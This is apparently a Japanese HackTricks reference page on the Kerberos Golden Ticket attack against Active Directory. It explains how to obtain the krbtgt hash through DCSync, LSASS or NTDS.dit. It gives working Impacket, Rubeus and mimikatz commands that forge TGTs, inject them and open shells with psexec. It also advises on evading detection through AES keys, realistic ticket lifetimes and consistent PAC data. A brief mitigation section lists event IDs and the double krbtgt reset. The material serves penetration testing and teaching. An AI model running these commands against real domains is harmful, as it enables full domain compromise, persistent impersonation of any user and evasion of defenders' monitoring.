# <span class="translation-source-anchor" id="golden-ticket"></span>ゴールデンチケット

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="golden-ticket-1"></span>ゴールデンチケット

**ゴールデンチケット**攻撃とは、**Active Directory (AD) の krbtgt アカウントの NTLM ハッシュ**を使用して、任意のユーザーになりすました**正規の Ticket Granting Ticket (TGT) を作成する**攻撃です。この手法は、なりすましたユーザーとしてドメイン内の**任意のサービスやマシンにアクセスできる**ため、特に有効です。**krbtgt アカウントの資格情報は自動的に更新されることがない**点を覚えておくことが重要です。<sup>[[1]](#references)</sup>

krbtgt アカウントの**NTLM ハッシュを取得する**には、さまざまな方法があります。ドメイン内の任意のドメインコントローラー (DC) 上にある**Local Security Authority Subsystem Service (LSASS) プロセス**または**NT Directory Services (NTDS.dit) ファイル**から抽出できます。さらに、**DCsync 攻撃を実行する**方法も、この NTLM ハッシュを取得するための手段です。Mimikatz の**lsadump::dcsync モジュール**や Impacket の**secretsdump.py スクリプト**などのツールを使って実行できます。これらの操作を行うには、通常、**ドメイン管理者権限または同等のアクセス権が必要**であることを強調しておきます。<sup>[[2]](#references)</sup>

NTLM ハッシュもこの目的に使用できますが、運用上のセキュリティを考慮し、**Advanced Encryption Standard (AES) Kerberos キー (AES128 および AES256) を使ってチケットを偽造する**ことを**強く推奨します**。現代のドメインでは、**RC4 の使用が段階的に廃止されつつあり**、Kerberos のテレメトリ上でより明確に目立つため、これはいっそう重要です。<sup>[[5]](#references)</sup>

```bash:From Linux
python ticketer.py -nthash 25b2076cda3bfd6209161a6c78a69c1c -domain-sid S-1-5-21-1339291983-1349129144-367733775 -domain jurassic.park stegosaurus
export KRB5CCNAME=/root/impacket-examples/stegosaurus.ccache
python psexec.py jurassic.park/stegosaurus@lab-wdc02.jurassic.park -k -no-pass
```

```bash:From Windows
# Rubeus
## The /ldap command will get the details from the LDAP (so you don't need to put the SID)
## The /printcmd option will print the complete command if later you want to generate a token offline
.\Rubeus.exe golden /rc4:<krbtgt_hash> /domain:<child_domain> /sid:<child_domain_sid> /sids:<parent_domain_sid>-519 /user:Administrator /ptt /ldap /nowrap /printcmd

# Example
.\Rubeus.exe golden /rc4:25b2076cda3bfd6209161a6c78a69c1c /domain:jurassic.park /sid:S-1-5-21-1339291983-1349129144-367733775 /user:stegosaurus /ptt /ldap /nowrap

#mimikatz
kerberos::golden /User:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /krbtgt:ff46a9d8bd66c6efd77603da26796f35 /id:500 /groups:512 /startoffset:0 /endin:600 /renewmax:10080 /ptt
.\Rubeus.exe ptt /ticket:ticket.kirbi
klist #List tickets in memory

# Example using aes key
kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /aes256:430b2fdb13cc820d73ecf123dddd4c9d76425d4c2156b89ac551efb9d591a439 /ticket:golden.kirbi
```

### <span class="translation-source-anchor" id="modern-ticket-crafting-notes"></span>最新のチケット作成に関する注意点

可能な場合は、まず**LDAP と SYSVOL を照会**し、値を手動で作り出すのではなく、実際のドメインポリシーとユーザーの PAC 値を使ってチケットを偽造します。<sup>[[4]](#references)</sup>

```bash
Rubeus.exe golden /aes256:<krbtgt_aes256> /user:<username> /ldap /printcmd /nowrap
```

- `/ldap` は DC に問い合わせ、より現実的な PAC の構築に使うユーザー、グループ、NetBIOS、ポリシーのデータを取得します。
- `/printcmd` は、取得した PAC フィールドを含むオフライン用のコマンドラインを出力します。後で LDAP に再度アクセスせずに同じチケットを偽造したい場合に便利です。
- `/extendedupndns` は、`samAccountName` とアカウント SID を含む新しい `UpnDns` PAC 要素を追加します。
- `/oldpac` は、新しい `Requestor` および `Attributes` PAC バッファーを削除します。これは主に、古い環境との互換性テストに役立つものであり、標準的な手法として使うものではありません。

Linux では、最近の Impacket バージョンでも、新しい PAC 構造を追加し、現実的な有効期間を設定できます。

```bash
python3 ticketer.py -aesKey <krbtgt_aes256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -user-id 500 -groups 512,513,518,519 -duration 10 \
  -extra-pac administrator
```

- `-duration` の単位は**時間**です。既定値は**10 年**で、目立ちます。
- `-extra-pac` は、新しい `UPN_DNS` PAC 情報を追加します。
- `-old-pac` は、従来の PAC レイアウトを強制します。
- PAC に追加の SID が必要な場合、`-extra-sid` が役立ちます（たとえば、[SID-History Injection](sid-history-injection.md)で解説する子ドメインから親ドメインへの権限昇格のシナリオなど）。

**いったん** **ゴールデンチケットを注入した状態になれば**、共有ファイル **(C$)** にアクセスしたり、サービスや WMI を実行したりできるため、**psexec** または **wmiexec** を使ってシェルを取得できます（winrm 経由ではシェルを取得できないようです）。

### <span class="translation-source-anchor" id="bypassing-common-detections"></span>一般的な検知を回避する

ゴールデンチケットを検出する最も一般的な方法は、ネットワーク上の**Kerberosトラフィックを検査する**ことです。デフォルトでは、Mimikatzは**TGTに10年間の有効期間を設定**するため、そのTGTを使った後続のTGS要求で異常として目立ちます。

`Lifetime : 3/11/2021 12:39:57 PM ; 3/9/2031 12:39:57 PM ; 3/9/2031 12:39:57 PM`

`/startoffset`、`/endin`、`/renewmax`パラメーターを使用すると、開始オフセット、期間、最大更新回数（すべて分単位）を設定できます。

```
Get-DomainPolicy | select -expand KerberosPolicy
```

残念ながら、TGTの有効期間は4769イベントには記録されないため、Windowsイベントログからこの情報を見つけることはできません。ただし、相関分析で確認できるのは、**先行する4768イベントなしに4769イベントが発生していること**です。**TGTなしでTGSを要求することはできません**。TGTが発行された記録がない場合、オフラインで偽造されたと推測できます。

**新しいWindowsビルド**では、イベントIDの**4768**と**4769**で、**暗号化の種類に関するテレメトリ**も大幅に強化されています。`krbtgt`、クライアント、サービスがすでにAESキーを持つドメインでは、**RC4（`0x17`）** を使った偽造TGT/TGSは、数年前よりはるかに容易に検出できます。これも**AESベースのゴールデンチケット**を優先し、ドメインの通常のKerberosポリシーにできるだけ合わせるべき理由の一つです。

OPSEC上のもう一つの問題は、**PACの整合性**です。あり得ないグループメンバーシップ、新しいPACバッファーの欠落、LDAP上のアカウントメタデータとの不一致があるチケットは、防御側がPACの内容をADデータと照合すると検出されやすくなります。DCが実際に発行したように見えるTGTが必要な場合は、以下を確認してください。

{{#ref}}
diamond-ticket.md
{{#endref}}

永続化には**環境による制限**もあります。`krbtgt`アカウントは**パスワード履歴を2世代分**保持するため、以前のキーで署名された偽造TGTは、**最初の** `krbtgt`のリセット後も有効な場合があります。そのため、防御側は **`krbtgt`を2回リセット**し、リセットの間にドメインの最大チケット有効期間以上待つことで、ゴールデンチケットを無効化します。<sup>[[3]](#references)</sup>

この検出を**回避する**には、ダイヤモンドチケットを確認してください。

### <span class="translation-source-anchor" id="mitigation"></span>緩和策

- 4624：アカウントのログオン
- 4672：管理者のログオン
- `Get-WinEvent -FilterHashtable @{Logname='Security';ID=4672} -MaxEvents 1 | Format-List –Property`

防御側ができるもう一つの小さな対策として、デフォルトのドメイン管理者アカウントなどの機密性の高いユーザーについて**4769イベントをアラート対象にする**ことや、通常AESチケットを発行するドメインで`krbtgt`に**RC4が使われた場合にアラートを出す**ことが挙げられます。<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Kerberos（II）：Kerberosを攻撃する方法](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [Kerberos：ゴールデンチケット](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-golden-tickets)
- [3] [ADフォレストの復旧 - krbtgtパスワードのリセット | Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-the-krbtgt-password)
- [4] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [5] [Microsoft – サービスアカウントのチケット発行におけるKerberos KDCのRC4使用を管理する方法（CVE-2026-20833）](https://support.microsoft.com/en-us/topic/how-to-manage-kerberos-kdc-usage-of-rc4-for-service-account-ticket-issuance-changes-related-to-cve-2026-20833-1ebcda33-720a-4da8-93c1-b0496e1910dc)

{{#include ../../banners/hacktricks-training.md}}
